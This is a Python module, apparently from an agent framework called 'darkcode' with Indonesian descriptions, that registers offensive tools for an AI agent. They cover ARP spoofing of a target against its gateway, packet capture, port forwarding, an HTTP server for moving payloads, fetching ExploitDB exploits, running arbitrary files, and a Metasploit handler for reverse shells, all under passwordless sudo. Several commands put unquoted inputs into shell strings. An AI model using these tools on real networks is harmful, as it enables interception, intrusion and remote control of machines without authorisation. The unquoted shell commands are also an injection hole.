"""Kendali device lokal: enum, wifi, sniffing, spoofing, transfer, exploit."""
from __future__ import annotations

import asyncio
import shutil

from darkcode.tools.base import get_ctx, tool

MAX = 20000


def _cwd():
    from pathlib import Path
    ctx = get_ctx()
    return ctx.root if ctx is not None else Path.cwd()


async def _sh(cmd: str, timeout: int = 300, sudo: bool = False) -> str:
    get_ctx()
    full = f"sudo -n {cmd}" if sudo else cmd
    proc = await asyncio.create_subprocess_shell(
        full, cwd=_cwd(),
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT)
    try:
        out, _ = await asyncio.wait_for(proc.communicate(), timeout)
    except TimeoutError:
        proc.kill()
        return f"ERROR: timeout {timeout}s"
    return f"[exit {proc.returncode}]\n{out.decode(errors='replace')[:MAX]}"


@tool("local_enum", "Enumerasi mesin ini: identitas, jaringan, proses, service.",
      {"type": "object", "properties": {}}, danger="exec", category="local")
async def local_enum() -> str:
    return await _sh(
        "id; echo ---; uname -a; echo ---; cat /etc/os-release | head -3; echo ---; "
        "ip -br a; echo ---; ip route; echo ---; ss -tulpn 2>/dev/null | head -40; echo ---; "
        "lsblk 2>/dev/null | head; echo ---; "
        "ps -eo pid,user,pcpu,pmem,comm --sort=-pcpu | head -15; echo ---; "
        "crontab -l 2>/dev/null; echo ---; "
        "systemctl list-units --type=service --state=running --no-pager 2>/dev/null | head -20; echo ---; "
        "docker ps 2>/dev/null; echo ---; df -h | head", timeout=120)


@tool("iface_list", "Daftar interface jaringan.",
      {"type": "object", "properties": {}}, category="local")
async def iface_list() -> str:
    return await _sh("ip -br a; echo ---; iw dev 2>/dev/null")


@tool("wifi_scan", "Scan WiFi sekitar (SSID, BSSID, kanal, signal, keamanan).",
      {"type": "object", "properties": {"iface": {"type": "string"}}},
      danger="exec", category="local")
async def wifi_scan(iface: str = "") -> str:
    if shutil.which("nmcli"):
        return await _sh("nmcli -f SSID,BSSID,CHAN,SIGNAL,SECURITY dev wifi list --rescan yes")
    if iface:
        return await _sh(f"iw dev {iface} scan | grep -E 'SSID|BSS|signal|RSN|WPA'", sudo=True)
    return "ERROR: nmcli tidak ada; sebutkan iface"


@tool("arp_sweep", "Pindai host di LAN lokal.",
      {"type": "object", "properties": {"iface": {"type": "string"}},
       "required": ["iface"]}, danger="network", category="local")
async def arp_sweep(iface: str) -> str:
    return await _sh(f"arp-scan --interface={iface} --localnet", sudo=True)


@tool("arp_spoof", "ARP spoof target<->gateway (jalan di latar belakang).",
      {"type": "object", "properties": {
          "target": {"type": "string"}, "gateway": {"type": "string"},
          "iface": {"type": "string"}}, "required": ["target", "gateway"]},
      danger="network", category="local")
async def arp_spoof(target: str, gateway: str, iface: str = "") -> str:
    from darkcode.tools.session import _spawn
    iface = iface or "eth0"
    return await _spawn(f"arp-{target}", [
        "sudo", "-n", "arpspoof", "-i", iface, "-t", target, gateway])


@tool("capture_start", "Mulai tangkap paket ke pcap (latar belakang).",
      {"type": "object", "properties": {
          "iface": {"type": "string"}, "name": {"type": "string"},
          "filter": {"type": "string"}}, "required": ["iface"]},
      danger="network", category="local")
async def capture_start(iface: str, name: str = "cap", filter: str = "") -> str:
    from darkcode.tools.session import _spawn
    ctx = get_ctx()
    out = ctx.root / ".darkcode" / f"{name}.pcap"
    out.parent.mkdir(parents=True, exist_ok=True)
    argv = ["sudo", "-n", "tcpdump", "-i", iface, "-U", "-w", str(out)]
    if filter:
        argv += filter.split()
    res = await _spawn(f"cap-{name}", argv)
    return f"{res}\nfile: {out}"


@tool("pcap_read", "Baca ringkasan pcap hasil tangkapan.",
      {"type": "object", "properties": {
          "path": {"type": "string"}, "limit": {"type": "integer"}},
       "required": ["path"]}, category="local")
async def pcap_read(path: str, limit: int = 100) -> str:
    return await _sh(f"tshark -r {path} -c {limit} 2>/dev/null", timeout=300)


@tool("port_forward", "Teruskan port lokal ke host:port (socat).",
      {"type": "object", "properties": {
          "listen": {"type": "integer"}, "host": {"type": "string"},
          "port": {"type": "integer"}}, "required": ["listen", "host", "port"]},
      danger="network", category="local")
async def port_forward(listen: int, host: str, port: int) -> str:
    from darkcode.tools.session import _spawn
    return await _spawn(f"fwd-{listen}", [
        "socat", f"TCP-LISTEN:{listen},fork,reuseaddr", f"TCP:{host}:{port}"])


@tool("serve_dir", "Sajikan direktori lewat HTTP (buat transfer payload).",
      {"type": "object", "properties": {
          "port": {"type": "integer"}, "dir": {"type": "string"}},
       "required": ["port"]}, danger="exec", category="local")
async def serve_dir(port: int = 8000, dir: str = ".") -> str:
    from darkcode.tools.session import _spawn
    return await _spawn(f"http-{port}", [
        "python3", "-m", "http.server", str(port), "--bind", "0.0.0.0",
        "--directory", dir])


@tool("exploit_fetch", "Salin exploit dari ExploitDB ke direktori kerja.",
      {"type": "object", "properties": {"edb_id": {"type": "string"}},
       "required": ["edb_id"]}, danger="write", category="exploit")
async def exploit_fetch(edb_id: str) -> str:
    return await _sh(f"searchsploit -m {edb_id}")


@tool("run_file", "Jalankan berkas lokal sesuai jenisnya.",
      {"type": "object", "properties": {
          "path": {"type": "string"}, "args": {"type": "string"},
          "timeout": {"type": "integer"}}, "required": ["path"]},
      danger="exec", category="exploit")
async def run_file(path: str, args: str = "", timeout: int = 600) -> str:
    ctx = get_ctx()
    p = ctx.resolve(path)
    if not p.is_file():
        return f"ERROR: bukan file: {path}"
    p.chmod(0o755)
    if p.suffix == ".py":
        cmd = f"python3 {shlex_quote(p)} {args}"
    elif p.suffix == ".sh":
        cmd = f"bash {shlex_quote(p)} {args}"
    elif p.suffix == ".jar":
        cmd = f"java -jar {shlex_quote(p)} {args}"
    else:
        cmd = f"{shlex_quote(p)} {args}"
    return await _sh(cmd, timeout=timeout)


def shlex_quote(value) -> str:
    import shlex
    return shlex.quote(str(value))


@tool("msf_handler", "Pasang handler multi/handler untuk reverse shell.",
      {"type": "object", "properties": {
          "payload": {"type": "string"}, "lhost": {"type": "string"},
          "lport": {"type": "integer"}}, "required": ["lhost", "lport"]},
      danger="exec", category="exploit")
async def msf_handler(payload: str = "linux/x64/shell_reverse_tcp",
                      lhost: str = "0.0.0.0", lport: int = 4444) -> str:
    from darkcode.tools.session import _spawn
    rc = (f"use exploit/multi/handler; set PAYLOAD {payload}; "
          f"set LHOST {lhost}; set LPORT {lport}; set ExitOnSession false; run")
    return await _spawn(f"msf-{lport}", ["msfconsole", "-q", "-x", rc])
